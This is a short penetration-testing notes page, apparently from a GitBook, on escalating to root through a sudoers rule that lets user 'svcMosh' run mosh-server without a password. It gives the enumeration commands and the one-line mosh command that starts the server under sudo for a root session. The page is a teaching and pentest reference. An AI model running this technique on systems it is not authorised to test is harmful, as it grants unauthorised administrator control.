---
title: "Sudo mosh-server Abuse | Linux Privilege Escalation"
description: >-
  Sudo (Mosh-Server) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo mosh-server

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (Mosh-Server)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
By checking permissions with the `sudo -l` command, we discover that the user **svcMosh** can run the binary **mosh-server** with admin privileges without providing a password

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (856).png" alt=""><figcaption></figcaption></figure>

> Since you can run **mosh-server** as root, you can use this to connect to **mosh** using **sudo** to run the server as administrator.

The following command will run **mosh-server** with root privileges, then establish a connection with the client **mosh**:

```bash
mosh --server="sudo /usr/bin/mosh-server" localhost
```

This will allow **mosh** to connect to the **mosh-server** server that is running as root on **localhost**. Using this method, you will have privileged access to the machine with administrator rights.

<figure><img src="../../.gitbook/assets/image (857).png" alt=""><figcaption></figcaption></figure>
